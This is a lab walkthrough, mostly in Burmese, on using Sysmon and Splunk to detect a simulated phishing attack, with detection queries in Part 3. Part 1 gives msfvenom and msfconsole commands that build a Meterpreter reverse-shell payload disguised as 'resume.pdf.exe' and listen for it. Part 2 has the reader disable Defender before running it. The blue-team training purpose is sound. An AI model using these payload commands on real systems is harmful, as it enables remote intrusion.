# Attack-Detection-with-Sysmon-and-Splunk

### **Lab Environment Overview**

ဤ Lab တွင် Windows 10 (Victim) ကို **Sysmon** နှင့် **Splunk Universal Forwarder** တို့ဖြင့် Install လုပ်ပြီး၊ **Kali Linux (Attacker)** မှ **`msfvenom`** ကို အသုံးပြုကာ Phishing Attack ပြုလုပ်ပုံနှင့် **Splunk** မှ ထို Attack ကို မည်သို့ စောင့်ကြည့်နိုင်ကြောင်း လက်တွေ့လေ့လာပါမည်။

  * **Attacker:** Kali Linux VM
  * **Victim:** Windows 10 VM
  * **Monitoring Server:** Security Onion (Splunk ပါဝင်သော) VM
  * **Network:** Bridged Adapter (VMs သုံးခုလုံးကို ကွန်ရက်တစ်ခုတည်းမှာ ထားရှိရန်)

### **Part 1: Attacker (Kali Linux) Setup**

1.  **Payload ဖန်တီးခြင်း:**
    `msfvenom` ကိုအသုံးပြုပြီး Windows အတွက် Meterpreter Payload ပါဝင်တဲ့ Executable File တစ်ခုကို ဖန်တီးပါ။

    ```sh
    msfvenom -p windows/x64/meterpreter/reverse_tcp LHOST=<KALI_IP> LPORT=4444 -f exe -o resume.pdf.exe
    ```

      * `<KALI_IP>` နေရာတွင် သင့် Kali VM ၏ IP Address ကို ထည့်ပါ။
      * `-o resume.pdf.exe` ဖြင့် File Extension ကို User မျက်စိရှုပ်အောင် `.pdf` ထည့်ထားပါသည်။

2.  **Listener ဖွင့်ခြင်း:**
    `msfconsole` ကိုဖွင့်ပြီး ဖန်တီးထားသော Payload မှ ပြန်ချိတ်ဆက်မည့် Connection ကို စောင့်ဆိုင်းပါ။

    ```sh
    msfconsole -q
    msf6 > use exploit/multi/handler
    msf6 exploit(multi/handler) > set PAYLOAD windows/x64/meterpreter/reverse_tcp
    msf6 exploit(multi/handler) > set LHOST <KALI_IP>
    msf6 exploit(multi/handler) > set LPORT 4444
    msf6 exploit(multi/handler) > exploit
    ```

      * `<KALI_IP>` နေရာတွင် သင့် Kali VM ၏ IP Address ကို ထည့်ပါ။

### **Part 2: Victim (Windows 10) Setup**

1.  **Defender ကိုပိတ်ခြင်း:**
    Windows 10 Defender ကို Real-time Protection ပိတ်ပေးပါ။ 

2.  **Sysmon နှင့် Splunk Universal Forwarder Install လုပ်ခြင်း:**

      * **Sysmon:** Sysinternals မှ Sysmon ကို download လုပ်ပြီး **sysmon.xml** configuration file ဖြင့် install လုပ်ပါ။
      * **Splunk Universal Forwarder:** Splunk website မှ download လုပ်ပြီး သင့် Security Onion Server ၏ IP ကို သတ်မှတ်ပေးပါ။ (Splunk Server သို့ Sysmon logs များပို့နိုင်ရန်)

3.  **Payload Run ခြင်း:**
    Kali မှ ဖန်တီးထားသော `resume.pdf.exe` ကို Windows 10 VM သို့ ပို့ဆောင်ပြီး Execute (run) လုပ်ပါ။

### **Part 3: Blue Team (Splunk) Analysis**

1.  **Sysmon Logs များ စစ်ဆေးခြင်း:**
    Payload ကို run ပြီးနောက် Splunk Dashboard ကိုဖွင့်ပြီး Search Bar တွင် အောက်ပါ Query ကိုရိုက်ထည့်ပါ။

    ```splunk
    index=windows sourcetype=XmlWinEventLog:Microsoft-Windows-Sysmon/Operational
    ```

    ဤ Query သည် Sysmon မှ ပို့သော logs အားလုံးကို ဖော်ပြပါမည်။

2.  **Malware Activity ရှာဖွေခြင်း:**
    Process Execution နှင့် Network Connection logs များကို အဓိကရှာဖွေပါ။

      * **Process Creation:**
        ```splunk
        index=windows EventCode=1 Image="C:\Users\...\resume.pdf.exe" | table _time, EventCode, Image, CommandLine
        ```
        ဒီ Query က `resume.pdf.exe` အလုပ်လုပ်ကြောင်းကို ဖော်ပြပါလိမ့်မယ်။
      * **Network Connection:**
        ```splunk
        index=windows EventCode=3 dest_ip="<KALI_IP>" | table _time, EventCode, ProcessId, SourceIp, DestinationIp, DestinationPort
        ```
        ဤ Query မှ Malware က Kali VM ဆီသို့ Reverse Shell (Port 4444) ချိတ်ဆက်နေကြောင်း ပြသပါလိမ့်မည်။

